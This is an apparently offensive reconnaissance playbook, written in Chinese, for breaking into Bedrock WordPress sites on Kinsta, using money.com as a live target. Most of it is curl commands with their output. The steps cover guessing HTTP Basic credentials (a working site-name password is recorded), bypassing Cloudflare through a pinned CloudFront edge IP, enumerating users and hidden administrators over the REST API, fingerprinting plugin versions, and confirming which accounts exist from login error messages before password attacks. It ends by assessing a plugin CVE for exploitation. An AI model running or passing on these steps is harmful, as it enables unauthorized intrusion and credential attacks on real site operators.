## 适用场景
目标站点是 Kinsta 托管的 Roots Bedrock 架构 WordPress：core 在 `/wp/`、content 目录被重命名为 `app/`（静态资源与 uploads 走独立的 img-* CloudFront/S3 域名），站点 home 可能挂在主域的子路径（如 `money.com/archives/`），而 `archives.money.com` 直连被 Cloudflare 挑战。

## 三条可复用判据
1. **后台目录 Basic 门 + 站点名口令**
   - `GET https://<host>/wp/wp-login.php` → `401`，`www-authenticate: Basic realm="restricted"`（nginx，Kinsta 常见）。
   - 试 `站点名:站点名`（本例 `money:archives` 即通），以及 `站点名:子域词`、`admin:admin` 对照。Basic 无锁定，可小字典。
   - 通了之后只解锁 wp-login/后台目录；真正的后台口令仍需另测。

2. **CloudFront 边缘路径绕 Cloudflare**
   - 找到主域的 CloudFront 边缘 IP（本例 13.33.67.115），用
     `curl --noproxy '*' --resolve money.com:443:<edge_ip> https://money.com/<home_path>/wp-json/`
   - CloudFront 的 `/<home_path>/*` behavior 回源时不带 Basic 门、也不经 Cloudflare 挑战，REST 匿名全开（用户枚举 users/pages/media、路由表、`?author=N` 泄漏隐藏管理员）。

3. **img 镜像站读插件版本**
   - `img-<sub>.domain` 常是 content 目录的 CloudFront→S3 镜像（CNAME 到 `*.cloudfront.net`）。
   - `https://img-<sub>.domain/app/plugins/<slug>/readme.txt` 200 即插件存在，正文 `Stable tag: x.y.z` 给精确版本；`*.php` 多返回 0 字节（回源执行而非源码）。以此做插件存在性/版本 oracle。

## Basic 层的完整验证序列（三步，含登录 oracle）

前置：目标解析在 Cloudflare 后（本例 104.18.30.95 / 104.18.31.95），带正常浏览器 UA 直连即可，**无需任何前置凭据**。

1) 无凭据基线 —— 确认 Basic 门存在
```
curl -sS -D - -o /dev/null https://<host>/wp/wp-login.php
# HTTP/2 401
# www-authenticate: Basic realm="restricted"
# server: cloudflare（回源是 nginx 的 401 页）
```

2) 带候选口令 —— 通过 Basic 层即拿到 WordPress 登录表单
```
curl -sS -D - -u <site>:<subdomain> https://<host>/wp/wp-login.php
# HTTP/2 200，约 6.4KB
# set-cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/wp/; secure
# <title>Log In ‹ ... — WordPress</title>
# 表单 action=https://<host>/wp/wp-login.php，字段 name="log" / "pwd" / "wp-submit"
```

3) 登录面可交互 —— 用错误口令探账号存在性（Basic 已过，此时 `login_error` 只反映 WP 账号真假）
```
curl -sS -u <site>:<subdomain> -X POST https://<host>/wp/wp-login.php \
  --data 'log=<user>&pwd=DefinitelyWrong_Pass1&wp-submit=Log+In&testcookie=1'
# body 含 id="login_error"：
#   账号不存在 → "Unknown username. Check again or try your email address."
#   账号存在   → "The password you entered for the username <user> is incorrect."
```

判据：401 → 200 且 title/表单齐全 = Basic 弱凭据成立；再用 `login_error` 文案筛出真实账号，最后才对该账号测口令（Basic 层无锁定、可先穷举 Basic 口令，WP 层注意登录失败锁定/限速）。

失败常见原因：
- 返回 Cloudflare 挑战页（403 / 1020）→ 出口 IP 被标记或缺 UA，换出口 IP、补正常 UA；或改走该域名的 CloudFront 边缘（`--resolve` + `--noproxy '*'`）。
- 仍是 401 但页面像 nginx 默认页 → 口令不对，换 `站点名:站点名` / `站点名:子域词` / `admin:admin` 对照。
- Basic 通了却 302 → 站点强制 https 或 home/siteurl 不一致，`-L` 跟随并看 Location。
- 200 但返回的是别的站点内容 → Host 与 SNI 不匹配，注意 `--resolve` 的域名要和请求的 Host 一致。

## 本例落点
Query Monitor 3.10.1 确认存在（落在 CVE-2026-4267 未鉴权反射 output encoding validation ≤3.20.3 区间），但 QM 面板只对 `view_query_monitor` 权限的登录用户渲染，未登录侧无法自触发 —— 需要后台会话才能利用。

## 注意
WP 的 `wordpress_logged_in_*` / `wordpress_test_cookie` 为 host-only（本例两条 path=/archives/ 与 /wp/，无 Domain 属性），不能作用到 `.money.com`，无法与主域其它 sink（如 `__mub` cookie 注入）联动。
